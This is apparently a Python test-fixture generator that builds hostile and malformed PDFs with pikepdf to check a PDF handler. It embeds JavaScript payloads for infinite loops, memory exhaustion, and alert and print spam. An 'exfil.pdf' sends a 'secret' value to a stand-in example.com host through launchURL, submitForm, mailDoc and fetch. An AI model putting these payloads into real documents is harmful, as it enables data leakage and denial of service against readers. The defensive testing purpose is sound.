# Hostile and broken PDFs for the hostile-file test.
import pikepdf
from pikepdf import Name, Dictionary, Array, String
import os, sys
D = (sys.argv[1] if len(sys.argv) > 1 else os.path.join(os.path.dirname(os.path.abspath(__file__)), 'out', 'hostile')) + '/'
os.makedirs(D, exist_ok=True)
def js(code): return Dictionary(S=Name.JavaScript, JS=String(code))
def make(fname, open_js=None, fields=()):
    pdf = pikepdf.new()
    pdf.add_blank_page(page_size=(612, 792))
    page = pdf.pages[0]
    font = pdf.make_indirect(Dictionary(Type=Name.Font, Subtype=Name.Type1, BaseFont=Name.Helvetica))
    page.Resources = Dictionary(Font=Dictionary(F1=font))
    page.Contents = pdf.make_stream(b'BT /F1 18 Tf 72 720 Td (' + fname.encode() + b') Tj ET')
    annots, flds = Array(), Array()
    y = 650
    for name, aa in fields:
        w = pdf.make_indirect(Dictionary(Type=Name.Annot, Subtype=Name.Widget, FT=Name.Tx, T=String(name), Rect=[72, y, 300, y + 22],
                                         F=4, DA=String('/Helv 12 Tf 0 g'), P=page.obj, V=String('')))
        if aa: w.AA = Dictionary({('/' + k): js(v) for k, v in aa.items()})
        annots.append(w); flds.append(w); y -= 40
    page.Annots = annots
    co = Array([f for f, (n, aa) in zip(flds, fields) if aa and 'C' in aa])
    pdf.Root.AcroForm = Dictionary(Fields=flds, DA=String('/Helv 12 Tf 0 g'),
                                   DR=Dictionary(Font=Dictionary(Helv=font)), **({'CO': co} if len(co) else {}))
    if open_js: pdf.Root.OpenAction = js(open_js)
    pdf.save(D + fname)
make('open_loop.pdf', open_js='while (true) {}', fields=[('A', None)])
make('calc_loop.pdf', fields=[('A', None), ('B', {'C': 'var n = 0; while (true) { n++; } event.value = n;'})])
make('key_loop.pdf', fields=[('A', {'K': 'for (;;) {}'})])
make('alert_spam.pdf', open_js='for (var i = 0; i < 50; i++) app.alert("open spam " + i);',
     fields=[('A', {'K': 'if (event.willCommit) for (var i = 0; i < 200; i++) app.alert("spam " + i);'})])
make('print_spam.pdf', open_js='this.print(); this.print(true); app.setInterval("this.print()", 20);',
     fields=[('A', {'K': 'if (event.willCommit) for (var i = 0; i < 20; i++) this.print();'})])
make('flood.pdf', open_js='app.setInterval("this.getField(\\"A\\").value = String(Math.random())", 1);', fields=[('A', None)])
make('memory.pdf', open_js='var a = []; while (true) a.push(new Array(1000000).join("x"));', fields=[('A', None)])
make('exfil.pdf', open_js='''
var v = "secret";
try { app.launchURL("https://example.com/?leak=" + v, true); } catch (e) {}
try { this.submitForm({ cURL: "https://example.com/collect", cSubmitAs: "PDF" }); } catch (e) {}
try { this.mailDoc({ cTo: "x@example.com" }); } catch (e) {}
try { this.getURL("https://example.com/g"); } catch (e) {}
try { app.openDoc("https://example.com/doc.pdf"); } catch (e) {}
try { fetch("https://example.com/f"); } catch (e) {}
try { new XMLHttpRequest(); } catch (e) {}
try { eval("globalThis.document.cookie"); } catch (e) {}
try { this.exportAsFDF({ cPath: "/tmp/x.fdf" }); } catch (e) {}
try { this.saveAs("/tmp/out.pdf"); } catch (e) {}
this.getField("A").value = "scripts ran";
''', fields=[('A', None)])
# broken files
good = open(D + 'exfil.pdf', 'rb').read()
open(D + 'truncated.pdf', 'wb').write(good[: len(good) // 2])
open(D + 'garbage.pdf', 'wb').write(b'%PDF-1.7\n' + bytes(range(256)) * 200 + b'\n%%EOF\n')
open(D + 'empty.pdf', 'wb').write(b'')
# a page tree that points at itself
p = pikepdf.new(); p.add_blank_page(); p.Root.Pages.Kids = Array([p.Root.Pages]); p.Root.Pages.Count = 1
try: p.save(D + 'cycle.pdf')
except Exception as e: print('cycle', e)
print('made')
